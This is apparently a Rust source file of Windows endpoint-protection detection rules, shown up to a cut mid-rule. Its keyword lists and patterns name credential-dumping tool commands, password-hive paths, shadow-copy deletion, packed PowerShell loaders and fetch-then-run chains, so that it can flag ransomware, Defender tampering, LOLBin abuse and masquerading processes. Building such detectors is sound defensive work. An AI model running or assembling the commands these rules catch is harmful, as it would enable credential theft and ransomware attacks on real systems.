use super::cmdline::{self, hide, Parsed};
use super::rules::{
    in_risky_dir, plain_path, rule, system_root_of, Action, Check, Ctx, Env, Rule, Severity, BROWSERS, OFFICE,
    POWERSHELL, SCRIPT_HOSTS,
};
use std::sync::LazyLock;

const COPIERS: &[&str] = &["cmd", "powershell", "pwsh", "robocopy", "xcopy", "tar", "7z", "7za", "rar", "winrar"];
const REGISTRY: &[&str] = &["reg", "powershell", "pwsh"];
const EDITORS: &[&str] =
    &["git", "notepad", "notepad++", "code", "rg", "grep", "findstr", "devenv", "wordpad", "less", "vim", "gh"];
const HOLLOW_TARGETS: &[&str] = &[
    "regasm",
    "regsvcs",
    "installutil",
    "msbuild",
    "aspnet_compiler",
    "vbc",
    "csc",
    "jsc",
    "rundll32",
    "regsvr32",
    "dllhost",
    "notepad",
    "applaunch",
    "cvtres",
];
const SYSTEM32_ONLY: &[&str] = &[
    "runtimebroker",
    "sihost",
    "conhost",
    "wuauclt",
    "audiodg",
    "fontdrvhost",
    "logonui",
    "lsaiso",
    "securityhealthservice",
    "smartscreen",
    "dashost",
];
const TWO_SYSTEM_DIRS: &[&str] = &["dllhost", "ctfmon", "taskmgr", "searchindexer", "userinit", "werfault"];
const LOOKALIKES: &[&str] = &[
    "scvhost",
    "svhost",
    "svchosts",
    "svchst",
    "svhosts",
    "schost",
    "lsasss",
    "lsas",
    "isass",
    "csrs",
    "crss",
    "cssrs",
    "winlogin",
    "winlogn",
    "winiogon",
    "explorerr",
    "iexplorer32",
    "spoolsvc",
    "taskhostww",
];
const CORE_NAMES: &[&str] =
    &["svchost", "lsass", "csrss", "winlogon", "services", "smss", "wininit", "explorer", "taskhostw", "spoolsv"];
const DOCUMENT_ENDINGS: &[&str] = &[
    ".pdf", ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".jpg", ".jpeg", ".png", ".txt", ".mp4", ".mp3", ".zip",
    ".csv", ".rtf",
];
const DROP_DIRS: &[&str] = &[
    r"\appdata\local\temp\",
    r"\windows\temp\",
    r"\downloads\",
    r"\users\public\",
    r"\$recycle.bin\",
    r"\perflogs\",
    r"%temp%\",
    r"%tmp%\",
    r"%public%\",
    r"$env:temp\",
    r"$env:tmp\",
    r"$env:public\",
];
const LOOSE_DIRS: &[&str] =
    &[r"\appdata\roaming\", r"\programdata\", r"%appdata%\", r"%programdata%\", r"$env:appdata\", r"$env:programdata\"];
const SCRIPT_ENDINGS: &[&str] = &[".js", ".jse", ".vbs", ".vbe", ".wsf", ".wsh", ".hta"];
const RUN_AFTER: &[&str] = &[
    "|cmd",
    "|powershell",
    "|pwsh",
    "|wscript",
    "|mshta",
    "&start",
    "&%temp%",
    "&%tmp%",
    "&%appdata%",
    "&%localappdata%",
    "&%public%",
    "&rundll32",
    "&regsvr32",
    "&msiexec",
    "&wscript",
    "&cscript",
    "&mshta",
    "&powershell",
];
const KNOWN_INSTALLERS: &[&str] = &[
    "community.chocolatey.org/install.ps1",
    "chocolatey.org/install.ps1",
    "get.scoop.sh",
    "astral.sh/uv/install.ps1",
    "astral.sh/uv/",
    "get.pnpm.io/install.ps1",
    "bun.sh/install.ps1",
    "deno.land/install.ps1",
    "raw.githubusercontent.com/scoopinstaller/install/master/install.ps1",
];

static LOADERS: LazyLock<Vec<String>> = LazyLock::new(|| {
    vec![
        hide!("i·ex"),
        hide!("invoke-ex·pression"),
        hide!("assem·bly]::lo·ad"),
        hide!("gzip·stream"),
        hide!("deflate·stream"),
        hide!("scriptblock]::cre·ate"),
    ]
});
static BASE64_CALL: LazyLock<String> = LazyLock::new(|| hide!("frombase·64string"));
static CREDENTIAL_TOOL: LazyLock<Vec<String>> = LazyLock::new(|| {
    vec![
        hide!("sekur·lsa::"),
        hide!("lsa·dump::"),
        hide!("privilege::de·bug"),
        hide!("kerberos::gol·den"),
        hide!("invoke-mimi·katz"),
        hide!("token::ele·vate"),
    ]
});
static HIVE_FILES: LazyLock<Vec<String>> = LazyLock::new(|| {
    vec![
        hide!(r"\config\s·am"),
        hide!(r"\config\secu·rity"),
        hide!(r"\config\sys·tem"),
        hide!(r"\ntds·.dit"),
        hide!(r"\ntds\nt·ds"),
    ]
});

fn words(items: &[&str]) -> Vec<String> {
    items.iter().map(|s| s.to_string()).collect()
}

fn strict(base: Rule) -> Rule {
    Rule { risky_severity: Some(Severity::Critical), risky_action: Some(Action::Kill), ..base }
}

fn tune(base: Rule, programs: &[&str], any: Vec<String>) -> Rule {
    Rule { programs: words(programs), via_shell: true, any, ..base }
}

pub fn dropped_path(text: &str) -> bool {
    DROP_DIRS.iter().any(|d| text.contains(d))
}

fn loose_path(text: &str) -> bool {
    dropped_path(text) || LOOSE_DIRS.iter().any(|d| text.contains(d))
}

fn rest_of(parsed: &Parsed, cmdline: &str) -> Vec<String> {
    let text = cmdline.trim_start();
    let rest = match text.strip_prefix('"') {
        Some(r) => r.split_once('"').map_or("", |(_, r)| r),
        None => text.split_once(' ').map_or("", |(_, r)| r),
    };
    if rest.is_empty() && !text.starts_with('"') && parsed.words.len() < 2 {
        return vec![];
    }
    cmdline::parse(rest).words
}

fn starts(words: &[String], wanted: &[&str]) -> bool {
    words.len() >= wanted.len() && words.iter().zip(wanted).all(|(w, p)| w == p)
}

fn renamed_tool(ctx: &Ctx<'_>) -> bool {
    let rest = rest_of(&ctx.parsed, &ctx.proc.cmdline);
    let wipe = hide!("de·lete");
    starts(&rest, &[&wipe, &hide!("sha·dows")])
        || starts(&rest, &[&hide!("shadow·copy"), &wipe])
        || (rest.iter().take(3).any(|w| *w == hide!("/url·cache")) && rest.iter().any(|w| w.starts_with("http")))
}

fn sliced(ctx: &Ctx<'_>) -> bool {
    let dense = &ctx.dense;
    let cuts = dense.matches(":~").count();
    let clock = dense.matches("%date:~").count() + dense.matches("%time:~").count();
    let loops = cmdline::has_word(&ctx.words, "/v:on") && cmdline::has_word(&ctx.words, "for");
    cuts.saturating_sub(clock) >= 4 || (loops && cuts > clock)
}

fn fetch_then_run(ctx: &Ctx<'_>) -> bool {
    let fetcher =
        ["curl", "wget", "certutil", "bitsadmin", "powershell"].iter().any(|p| cmdline::has_word(&ctx.words, p));
    let Some(at) = ctx.dense.find("http") else { return false };
    fetcher && RUN_AFTER.iter().any(|r| ctx.dense[at..].contains(r))
}

fn packed_loader(ctx: &Ctx<'_>) -> bool {
    ctx.dense.contains(BASE64_CALL.as_str()) && {
        let word = cmdline::has_word(&ctx.words, &LOADERS[0]);
        word || LOADERS[1..].iter().any(|l| ctx.dense.contains(l.as_str()))
    }
}

fn wrong_place(ctx: &Ctx<'_>, env: &dyn Env) -> bool {
    let name = ctx.name.as_str();
    let dirs: &[&str] = if SYSTEM32_ONLY.contains(&name) {
        &["system32"]
    } else if TWO_SYSTEM_DIRS.contains(&name) {
        &["system32", "syswow64"]
    } else {
        return false;
    };
    let path = plain_path(&ctx.proc.image);
    let root = system_root_of(&env.system_root());
    path.as_bytes().get(1) == Some(&b':')
        && !path.starts_with(&format!(r"{root}\winsxs\"))
        && !path.starts_with(&format!(r"{root}\systemapps\"))
        && !dirs.iter().any(|d| path == format!(r"{root}\{d}\{name}.exe"))
}

fn lookalike(name: &str) -> bool {
    if LOOKALIKES.contains(&name) {
        return true;
    }
    if CORE_NAMES.contains(&name) || !name.contains(['0', '1', '|']) {
        return false;
    }
    let plain = name.replace('0', "o").replace(['1', '|'], "l");
    CORE_NAMES.contains(&plain.as_str())
}

fn double_ending(image: &str) -> bool {
    let path = plain_path(image);
    let file = path.rsplit('\\').next().unwrap_or(&path);
    let Some(stem) = [".exe", ".scr", ".com", ".pif"].iter().find_map(|e| file.strip_suffix(e)) else { return false };
    DOCUMENT_ENDINGS.iter().any(|d| stem.trim_end().ends_with(d)) || stem.contains("        ")
}

fn no_arguments(ctx: &Ctx<'_>) -> bool {
    !ctx.proc.cmdline.trim().is_empty() && rest_of(&ctx.parsed, &ctx.proc.cmdline).is_empty()
}

pub fn known_installer(words: &[String], dense: &str) -> bool {
    if dense.len() > 400 {
        return false;
    }
    let known = |text: &str| {
        KNOWN_INSTALLERS.iter().any(|k| {
            text.strip_prefix(k)
                .is_some_and(|rest| k.ends_with('/') || rest.is_empty() || rest.starts_with(['|', ')', ';']))
        })
    };
    let bare = |w: &str| w.strip_prefix("https://").unwrap_or(w).to_string();
    let links: Vec<&str> = dense.split("://").skip(1).collect();
    if dense.contains("http://") || !links.iter().all(|l| known(l)) {
        return false;
    }
    let verbs = [hide!("ir·m"), hide!("iw·r")];
    let mut targets = words
        .windows(2)
        .filter(|w| verbs.contains(&w[0]))
        .flat_map(|w| [&w[1]])
        .filter(|w| !w.starts_with('/'))
        .peekable();
    (targets.peek().is_some() || !links.is_empty()) && targets.all(|w| known(&bare(w)))
}

pub fn check(check: Check, ctx: &Ctx<'_>, env: &mut dyn Env) -> bool {
    let image = &ctx.proc.image;
    match check {
        Check::RenamedTool => renamed_tool(ctx),
        Check::SlicedText => sliced(ctx),
        Check::FetchThenRun => fetch_then_run(ctx),
        Check::PackedLoader => packed_loader(ctx),
        Check::DroppedPath => dropped_path(&ctx.parsed.flat) || dropped_path(&ctx.dense),
        Check::LoosePath => loose_path(&ctx.parsed.flat) || loose_path(&ctx.dense),
        Check::ScriptInDropDir => {
            let flat = &ctx.parsed.flat;
            dropped_path(flat) && SCRIPT_ENDINGS.iter().any(|e| flat.ends_with(e) || flat.contains(&format!("{e} ")))
        }
        Check::WrongPlace => wrong_place(ctx, env),
        Check::Lookalike => lookalike(&ctx.name) && env.signer(image).is_none(),
        Check::DoubleEnding => double_ending(image) && env.signer(image).is_none(),
        Check::NoArguments => ctx.parent != "services" && no_arguments(ctx),
        Check::UnsignedDrop => in_risky_dir(image) && env.signer(image).is_none(),
        Check::CredentialTool => {
            !EDITORS.contains(&ctx.name.as_str()) && CREDENTIAL_TOOL.iter().any(|t| ctx.dense.contains(t.as_str()))
        }
        Check::HiveCopy => {
            !EDITORS.contains(&ctx.name.as_str())
                && ctx.dense.contains(hide!("harddiskvolumeshadow·copy").as_str())
                && HIVE_FILES.iter().any(|t| ctx.dense.contains(t.as_str()))
        }
        _ => false,
    }
}

pub fn rules() -> Vec<Rule> {
    use Action::*;
    use Severity::*;
    let mut out = recovery();
    out.extend(security());
    out.extend(access());
    out.extend(running());
    out.extend(startup());
    out.push(Rule {
        check: Some(Check::RenamedTool),
        ..rule(
            "ransom.renamed-tool",
            Critical,
            Kill,
            "A renamed Windows tool was used for an attack command",
            "The command only makes sense for a Windows admin tool, but the program has another name. Attackers rename these tools to stay unseen.",
        )
    });
    out
}

fn recovery() -> Vec<Rule> {
    use Action::*;
    use Severity::*;
    let stops = |names: &[&str]| -> Vec<String> {
        names.iter().flat_map(|n| [format!("stop {n}"), format!("config {n} start= disabled")]).collect()
    };
    let backup = [
        "vss",
        "swprv",
        "wbengine",
        "sdrsvc",
        "veeam*",
        "sql*",
        "mssql*",
        "mysql*",
        "postgresql*",
        "oracle*",
        "backup*",
        "acronis*",
        "msexchange*",
        "zoolz*",
    ];
    let mut service_words = stops(&backup);
    service_words.extend(backup.iter().map(|n| format!("config {n} start=disabled")));
    vec![
        strict(tune(
            rule(
                "ransom.recovery-off",
                Warning,
                Alert,
                "Windows recovery was switched off",
                "Without the recovery environment you can't repair Windows after an attack. Turn it on again with `reagentc /enable` if you didn't do this.",
            ),
            &["reagentc"],
            words(&["/disable"]),
        )),
        strict(Rule {
            text_all: vec!["systemrestore".into()],
            text_any: words(&["disablesr", "disableconfig"]),
            none: words(&["query", "delete"]),
            ..tune(
                rule(
                    "ransom.restore-off",
                    Warning,
                    Alert,
                    "System Restore was switched off by policy",
                    "Ransomware turns System Restore off so you can't roll Windows back.",
                ),
                REGISTRY,
                vec![],
            )
        }),
        strict(tune(
            rule(
                "ransom.restore-off-ps",
                Warning,
                Alert,
                "System Restore was switched off",
                "Ransomware turns System Restore off so you can't roll Windows back.",
            ),
            POWERSHELL,
            words(&["disable-computerrestore"]),
        )),
        strict(tune(
            rule(
                "ransom.stop-services",
                Info,
                Alert,
                "A backup or database service was stopped",
                "Ransomware stops these services so it can encrypt their files. Developers and backup programs do it too, so it only matters when an unknown program does it.",
            ),
            &["net", "net1", "sc"],
            service_words,
        )),
        strict(tune(
            rule(
                "ransom.stop-databases",
                Info,
                Alert,
                "A database was forced to close",
                "Ransomware closes databases so it can encrypt their files. Developers do it too, so it only matters when an unknown program does it.",
            ),
            &["taskkill"],
            words(&["/im sqlservr", "/im sqlwriter", "/im oracle", "/im mysqld*", "/im postgres", "/im msaccess"]),
        )),
        strict(Rule {
            text_any: words(&["*.bak", "*.vhd", "*.bkf", "*.wbcat", "*.vbk", "backup*.*"]),
            ..tune(
                rule(
                    "ransom.backup-files",
                    Warning,
                    Alert,
                    "Backup files were deleted in bulk",
                    "Ransomware deletes backup files on every drive before it encrypts the rest.",
                ),
                &["cmd"],
                words(&["del /s", "del /f /s", "erase /s", "del /s /f"]),
            )
        }),
    ]
}

fn security() -> Vec<Rule> {
    use Action::*;
    use Severity::*;
    vec![
        strict(Rule {
            text_all: vec!["windowsdefender".into()],
            text_any: vec![
                hide!("disableanti·spyware"),
                hide!("disableanti·virus"),
                hide!("disablerealtime·monitoring"),
                hide!("disablebehavior·monitoring"),
                hide!("disableioav·protection"),
                hide!("disablescript·scanning"),
                hide!("disableblockat·firstseen"),
                hide!("disableonaccess·protection"),
                hide!(r"windowsdefender\exclu·sions"),
            ],
            none: words(&["query", "delete", "/d 0", "/d 0x0", "/value 0"]),
            ..tune(
                rule(
                    "defender.policy",
                    Critical,
                    Alert,
                    "A program tried to turn Microsoft Defender off in the registry",
                    "These settings weaken Defender without showing it in Windows Security. Malware sets them before it does anything else.",
                ),
                REGISTRY,
                vec![],
            )
        }),
        strict(tune(
            rule(
                "defender.signatures",
                Critical,
                Alert,
                "Microsoft Defender's virus definitions were removed",
                "Without definitions Defender finds almost nothing. Open Windows Security and check for updates.",
            ),
            &["mpcmdrun"],
            words(&["/removedefinitions"]),
        )),
        strict(tune(
            rule(
                "defender.service",
                Critical,
                Alert,
                "A program tried to stop Microsoft Defender",
                "Nothing you install needs Defender's service stopped. Malware does this to work undisturbed.",
            ),
            &["net", "net1", "sc", "taskkill"],
            words(&[
                "stop windefend",
                "config windefend start= disabled",
                "config windefend start=disabled",
                "delete windefend",
                "stop wdnissvc",
                "stop sense",
                "/im msmpeng",
            ]),
        )),
        strict(Rule {
            all: words(&["off"]),
            ..tune(
                rule(
                    "firewall.off",
                    Warning,
                    Alert,
                    "Windows Firewall was switched off",
                    "This lets other computers reach programs on your PC. Turn it on again in Windows Security if you didn't do this.",
                ),
                &["netsh"],
                words(&[
                    "set allprofiles state",
                    "set currentprofile state",
                    "set publicprofile state",
                    "set privateprofile state",
                    "set domainprofile state",
                ]),
            )
        }),
        strict(tune(
            rule(
                "firewall.off-old",
                Warning,
                Alert,
                "Windows Firewall was switched off",
                "This lets other computers reach programs on your PC. Turn it on again in Windows Security if you didn't do this.",
            ),
            &["netsh"],
            words(&["set opmode disable", "set opmode mode=disable"]),
        )),
        strict(Rule {
            text_all: vec!["set-netfirewallprofile".into()],
            text_any: words(&["-enabledfalse", "-enabled$false", "-enabled:false", "-enabled:$false"]),
            ..tune(
                rule(
                    "firewall.off-ps",
                    Warning,
                    Alert,
                    "Windows Firewall was switched off with PowerShell",
                    "This lets other computers reach programs on your PC. Turn it on again in Windows Security if you didn't do this.",
                ),
                POWERSHELL,
                vec![],
            )
        }),
        strict(Rule {
            programs: vec![hide!("bcd·edit")],
            via_shell: true,
            any: words(&["testsigning on", "nointegritychecks on", "testsigning yes", "nointegritychecks yes"]),
            ..rule(
                "boot.unsigned-drivers",
                Warning,
                Alert,
                "Windows was told to accept drivers without a trusted signature",
                "This opens the door to malicious drivers, which can switch off every protection. Only driver developers need it.",
            )
        }),
        strict(Rule {
            text_all: vec![r"policies\system".into()],
            text_any: words(&["enablelua", "consentpromptbehavioradmin", "promptonsecuredesktop"]),
            none: words(&["query", "/d 1", "/d 5", "/d 2", "/d 0x1", "/value 1"]),
            ..tune(
                rule(
                    "uac.off",
                    Warning,
                    Alert,
                    "The Windows administrator prompt was switched off",
                    "Without this prompt any program can take full control without asking.",
                ),
                REGISTRY,
                vec![],
            )
        }),
        Rule {
            text_any: vec![
                hide!(r"classes\ms-sett·ings\shell"),
                hide!(r"classes\msc·file\shell"),
                hide!(r"classes\exe·file\shell"),
                hide!(r"classes\folder\shell\op·en"),
                hide!(r"classes\launcher.system·settings\shell"),
                "delegateexecute".into(),
            ],
            none: words(&["query", "delete"]),
            ..tune(
                rule(
                    "uac.bypass",
                    Critical,
                    Kill,
                    "A program tried to get administrator rights without asking you",
                    "It changed a hidden setting that makes a Windows tool start another program as administrator. Only malware does this.",
                ),
                REGISTRY,
                vec![],
            )
        },
        Rule {
            programs: words(&["cmd", "powershell", "pwsh", "mshta", "wscript", "cscript", "rundll32"]),
            parents: words(&["fodhelper", "computerdefaults", "sdclt", "wsreset", "slui"]),
            ..rule(
                "uac.bypass-child",
                Critical,
                Kill,
                "A Windows settings tool started a command prompt as administrator",
                "These Windows tools never start a command prompt themselves. Malware uses them to skip the administrator prompt.",
            )
        },
    ]
}

fn access() -> Vec<Rule> {
    use Action::*;
    use Severity::*;
    vec![
        Rule {
            check: Some(Check::CredentialTool),
            ..rule(
                "creds.tool",
                Critical,
                Kill,
                "A password stealing tool was started",
                "The command belongs to a well-known tool that reads Windows passwords from memory.",
            )
        },
        Rule {
            check: Some(Check::HiveCopy),
            ..rule(
                "creds.hive-copy",
                Critical,
                Kill,
                "A program tried to copy the Windows password database",
                "The file that holds the password hashes of this PC was copied from a hidden snapshot. Attackers crack the hashes later.",
            )
        },
        Rule {
            all: words(&["save"]),
            ..tune(
                rule(
                    "creds.hive-save",
                    Critical,
                    Kill,
                    "A program tried to save the Windows password database",
                    "This part of the registry holds the password hashes of this PC. Attackers save it and crack the hashes later.",
                ),
                &["reg"],
                vec![
                    hide!(r"hklm\s·am"),
                    hide!(r"hklm\secu·rity"),
                    hide!(r"hkey_local_machine\s·am"),
                    hide!(r"hkey_local_machine\secu·rity"),
                ],
            )
        },
        strict(Rule {
            all: words(&["save"]),
            ..tune(
                rule(
                    "creds.hive-save-system",
                    Warning,
                    Alert,
                    "The Windows system registry was saved to a file",
                    "It contains the key that unlocks the password database. Backup tools also do this.",
                ),
                &["reg"],
                words(&[r"hklm\system", r"hkey_local_machine\system"]),
            )
        }),
        Rule {
            programs: words(&["ntdsutil"]),
            any: words(&["ifm", "ac", "activate"]),
            ..rule(
                "creds.domain",
                Critical,
                Kill,
                "A program tried to copy a company's password database",
                "ntdsutil can copy the passwords of a whole company network. Home PCs never need it.",
            )
        },
        Rule {
            text_all: vec!["comsvcs".into()],
            text_any: vec![hide!("mini·dump"), "#24".into(), "#+24".into()],
            ..tune(
                rule(
                    "creds.memory-dump",
                    Critical,
                    Kill,
                    "A program tried to copy another program's memory",
                    "This trick is used to read Windows passwords from memory with a built-in file.",
                ),
                &["rundll32"],
                vec![],
            )
        },
        Rule {
            programs: words(&["procdump*", "dumpert*", "nanodump*"]),
            all: vec![hide!("ls·ass")],
            ..rule(
                "creds.lsass-dump",
                Critical,
                Kill,
                "A program tried to copy the memory that holds Windows passwords",
                "The process it copies holds the passwords of everyone signed in to this PC.",
            )
        },
        strict(Rule {
            text_any: words(&["logindata", "logins.json", "key4.db", "cookies.sqlite", r"\network\cookies"]),
            ..tune(
                rule(
                    "creds.browser-copy",
                    Warning,
                    Alert,
                    "Saved browser passwords or cookies were copied",
                    "The files hold your logins. Backup programs copy them too; make sure you know what did this.",
                ),
                COPIERS,
                vec![],
            )
        }),
        strict(Rule {
            text_any: words(&[r"\mozilla\firefox\profiles", r"\userdata\default", r"\.ssh", r"\.aws", r"\.kube"]),
            ..tune(
                rule(
                    "creds.profile-copy",
                    Info,
                    Alert,
                    "A folder with logins or keys was copied",
                    "Browser profiles and key folders are what password stealers take.",
                ),
                COPIERS,
                words(&[
                    "copy*",
                    "xcopy",
                    "robocopy",
                    "compress-archive",
                    "a",
                    "move*",
                    "/cf",
                    "/czf",
                    "/acf",
                    "/caf",
                    "cf",
                    "czf",
                    "tar",
                ]),
            )
        }),
        strict(Rule {
            programs: words(BROWSERS),
            any: words(&["/-remote-debugging-port*", "/-remote-debugging-pipe*"]),
            ..rule(
                "creds.browser-debug",
                Info,
                Alert,
                "A program took remote control of your browser",
                "Started this way, a browser hands over cookies and open pages. Developer tools use it too.",
            )
        }),
        Rule {
            text_any: words(&["password", "passwd", "credential"]),
            risky_severity: Some(Critical),
            risky_action: Some(Kill),
            ..tune(
                rule(
                    "creds.search",
                    Info,
                    Alert,
                    "Your files were searched for passwords",
                    "Attackers look for passwords in documents and settings files.",
                ),
                &["findstr"],
                words(&["/s*"]),
            )
        },
        strict(Rule {
            all: words(&["/add"]),
            ..tune(
                rule(
                    "account.admin",
                    Warning,
                    Alert,
                    "An account was made administrator",
                    "Attackers add their own administrator so they can come back later. Check Settings > Accounts if you didn't do this.",
                ),
                &["net", "net1"],
                words(&["localgroup administrators", "localgroup administratoren", "localgroup administrateurs"]),
            )
        }),
        strict(Rule {
            all: words(&["/add"]),
            ..tune(
                rule(
                    "account.new",
                    Info,
                    Alert,
                    "A Windows account was added",
                    "Attackers add an account so they can come back later.",
                ),
                &["net", "net1"],
                words(&["user"]),
            )
        }),
        strict(Rule {
            text_any: words(&["fdenytsconnections"]),
            none: words(&["query", "/d 1", "/value 1"]),
            ..tune(
                rule(
                    "remote.desktop-on",
                    Warning,
                    Alert,
                    "Remote Desktop was switched on",
                    "Other people can now sign in to this PC over the network if they know a password. Turn it off in Settings > System > Remote Desktop if you didn't do this.",
                ),
                REGISTRY,
                vec![],
            )
        }),
    ]
}

fn running() -> Vec<Rule> {
    use Action::*;
    use Severity::*;
    vec![
        strict(Rule {
            programs: words(&["cmd"]),
            check: Some(Check::FetchThenRun),
            ..rule(
                "cmd.fetch-run",
                Warning,
                Alert,
                "A command downloaded a file and ran it straight away",
                "Fake \"verify you are human\" pages ask you to paste a command like this. If a website told you to do it, scan your PC now.",
            )
        }),
        strict(Rule {
            programs: words(&["conhost"]),
            all: words(&["/-headless"]),
            any: words(&["powershell", "pwsh", "cmd", "mshta", "curl", "wscript", "rundll32"]),
            ..rule(
                "cmd.headless",
                Warning,
                Alert,
                "A command was started without any window",
                "Malware hides its commands this way. A few maintenance tasks do it too.",
            )
        }),
        strict(Rule {
            programs: words(&["cmd"]),
            check: Some(Check::SlicedText),
            ..rule(
                "cmd.sliced",
                Warning,
                Alert,
                "A command was put together from small pieces",
                "Cutting a command into pieces hides what it does. Normal scripts have no reason for it.",
            )
        }),
        strict(Rule {
            programs: words(POWERSHELL),
            via_shell: true,
            check: Some(Check::PackedLoader),
            ..rule(
                "ps.packed-loader",
                Warning,
                Alert,
                "PowerShell unpacked hidden code and ran it",
                "The real script was packed inside the command so that nobody can read it.",
            )
        }),
        strict(Rule {
            programs: words(&["wscript", "cscript", "mshta"]),
            check: Some(Check::ScriptInDropDir),
            ..rule(
                "script.from-download",
                Warning,
                Alert,
                "A downloaded script was opened",
                "Invoices and documents never come as .js or .vbs files. Opening one is a common way to get infected.",
            )
        }),
        Rule {
            programs: words(POWERSHELL),
            parents: words(SCRIPT_HOSTS),
            ..rule(
                "script.powershell",
                Info,
                Alert,
                "A script file started PowerShell",
                "Some tools start PowerShell this way to avoid a window. Malicious scripts do it too.",
            )
        },
        Rule {
            programs: words(POWERSHELL),
            parents: words(SCRIPT_HOSTS),
            text_any: vec!["http".into(), hide!("downl·oad"), BASE64_CALL.clone()],
            ..rule(
                "script.powershell-fetch",
                Critical,
                Kill,
                "A script file started PowerShell to download or unpack code",
                "This is the usual second step after opening a malicious .js or .vbs attachment.",
            )
        },
        strict(Rule {
            programs: words(&["python*", "py"]),
            via_shell: true,
            any: words(&["/c"]),
            text_all: words(&["exec("]),
            text_any: words(&["http", "b64decode", "urlopen"]),
            ..rule(
                "script.python-fetch",
                Warning,
                Alert,
                "Python downloaded code and ran it straight away",
                "A command like this runs whatever the other side sends.",
            )
        }),
        strict(Rule {
            programs: words(&["node"]),
            via_shell: true,
            any: words(&["/e", "/-eval"]),
            text_all: words(&["http"]),
            text_any: words(&["eval(", "child_process", "newfunction("]),
            ..rule(
                "script.node-fetch",
                Warning,
                Alert,
                "Node.js downloaded code and ran it straight away",
                "A command like this runs whatever the other side sends.",
            )
        }),
        tune(
            rule(
                "lolbin.bits-notify",
                Critical,
                Kill,
                "A hidden download job was told to start a program",
                "Windows' background download service was set to run a program again and again. Only malware uses this.",
            ),
            &["bitsadmin"],
            vec![hide!("/setnotify·cmdline")],
        ),
        strict(Rule {
            programs: words(&["rundll32", "regsvr32"]),
            text_any: words(&[".dll", ".ocx", ".dat", ".bin"]),
            check: Some(Check::LoosePath),
            ..rule(
                "lolbin.dropped-library",
                Info,
                Alert,
                "Windows was told to load a library from a download or temporary folder",
                "Installers sometimes do this. Malware does it to run inside a trusted Windows program.",
            )
        }),
        strict(Rule {
            programs: words(&["cmstp"]),
            any: words(&["/s", "/ni", "/au"]),
            ..rule(
                "lolbin.cmstp",
                Warning,
                Alert,
                "A connection profile was installed without asking",
                "Attackers use this old Windows tool to run code and skip the administrator prompt.",
            )
        }),
        strict(Rule {
            programs: words(&["hh"]),
            text_any: words(&["http://", "https://"]),
            ..rule(
                "lolbin.help-url",
                Warning,
                Alert,
                "Windows Help opened a page from the internet",
                "Help files can run code. They normally come with a program, not from the internet.",
            )
        }),
        Rule {
            programs: words(&["cmd", "powershell", "pwsh", "mshta", "wscript", "cscript", "rundll32"]),
            parents: words(&["hh"]),
            ..rule(
                "lolbin.help-child",
                Critical,
                Kill,
                "A help file started a command",
                "Help files only show text. This one tried to run something.",
            )
        },
        strict(tune(
            rule(
                "lolbin.wmic-remote",
                Warning,
                Alert,
                "A command was started on another computer",
                "Attackers move from one PC to the next this way.",
            ),
            &["wmic"],
            words(&["/node:*"]),
        )),
        tune(
            rule(
                "lolbin.wmic-url",
                Critical,
                Kill,
                "WMIC loaded a script from the internet",
                "This trick runs remote code through a signed Windows tool.",
            ),
            &["wmic"],
            vec![hide!("/for·mat:ht·tp*"), hide!("/for·mat:f·tp*"), r"/format:\\*".into()],
        ),
        strict(Rule {
            programs: words(&["forfiles", "pcalua"]),
            any: words(&["powershell", "pwsh", "mshta", "rundll32", "regsvr32", "wscript", "cscript", "calc", "http*"]),
            ..rule(
                "lolbin.indirect",
                Warning,
                Alert,
                "A Windows helper tool was used to start another program",
                "Attackers do this so that the real program doesn't look suspicious.",
            )
        }),
        strict(Rule {
            text_any: words(&[r"/y\\", r"/y/\\", "/vss"]),
            ..tune(
                rule(
                    "lolbin.esentutl-copy",
                    Warning,
                    Alert,
                    "A database tool was used to copy a file",
                    "esentutl can copy locked files and files from other computers. Attackers use it for passwords and downloads.",
                ),
                &["esentutl"],
                words(&["/y"]),
            )
        }),
        Rule {
            parents: OFFICE.iter().filter(|o| **o != "outlook").map(|s| s.to_string()).collect(),
            check: Some(Check::UnsignedDrop),
            lolbin: false,
            ..rule(
                "doc.dropped-program",
                Critical,
                Kill,
                "A document started an unknown program",
                "The program has no signature and sits in a temporary or download folder. Malicious documents drop programs like this.",
            )
        },
        strict(Rule {
            programs: words(HOLLOW_TARGETS),
            check: Some(Check::NoArguments),
            ..rule(
                "masq.hollow",
                Info,
                Alert,
                "An unknown program started a Windows tool that does nothing on its own",
                "Malware starts a trusted Windows tool like this and then swaps its code for its own.",
            )
        }),
        Rule {
            programs: words(&["svchost"]),
            check: Some(Check::NoArguments),
            ..rule(
                "masq.bare-host",
                Critical,
                Kill,
                "A fake Windows service process was started",
                "The real one always says which services it runs. Without that it is used to hide malware.",
            )
        },
        Rule {
            check: Some(Check::WrongPlace),
            lolbin: false,
            ..rule(
                "masq.location-more",
                Critical,
                KillQuarantine,
                "A program pretended to be a Windows system process",
                "It uses the name of a Windows program but runs from the wrong folder. Malware does this to hide in Task Manager.",
            )
        },
        Rule {
            check: Some(Check::Lookalike),
            lolbin: false,
            ..rule(
                "masq.lookalike",
                Critical,
                KillQuarantine,
                "A program copied the name of a Windows system process with a small change",
                "The name is one letter away from a real Windows process and the file isn't signed.",
            )
        },
        Rule {
            check: Some(Check::DoubleEnding),
            lolbin: false,
            ..rule(
                "masq.double-ending",
                Critical,
                KillQuarantine,
                "A program pretended to be a document",
                "The file looks like a document or picture, but it's a program without a signature.",
            )
        },
        strict(Rule {
            any: vec![
                hide!("strat·um+tcp:*"),
                hide!("strat·um+ssl:*"),
                hide!("strat·um+tls:*"),
                "/-donate-level*".into(),
                "/-coin=*".into(),
                "/-algo=rx*".into(),
                "/-randomx*".into(),
            ],
            lolbin: false,
            ..rule(
                "miner.start",
                Warning,
                Alert,
                "A crypto miner was started",
                "It uses your processor or graphics card to earn money for someone. If you didn't set it up yourself, it's malware.",
            )
        }),
        strict(Rule {
            programs: words(&["anydesk*", "rustdesk*", "teamviewer*", "supremo*", "dwagent*", "ultraviewer*"]),
            any: words(&["/-silent*", "/silent*", "/-install", "/s", "/-start-with-win", "/verysilent"]),
            lolbin: false,
            ..rule(
                "remote.silent-install",
                Warning,
                Alert,
                "A remote control program was installed without showing it",
                "Whoever set it up can control this PC. Remove it if it wasn't you.",
            )
        }),
        strict(Rule {
            text_any: words(&["screenconnect", "connectwise", "atera", "splashtop", "anydesk", "simplehelp", "netsupport"]),
            ..tune(
                rule(
                    "remote.silent-package",
                    Warning,
                    Alert,
                    "A remote control program was installed without showing it",
                    "Whoever set it up can control this PC. Remove it if it wasn't you.",
                ),
                &["msiexec"],
                words(&["/q*"]),
            )
        }),
        strict(Rule {
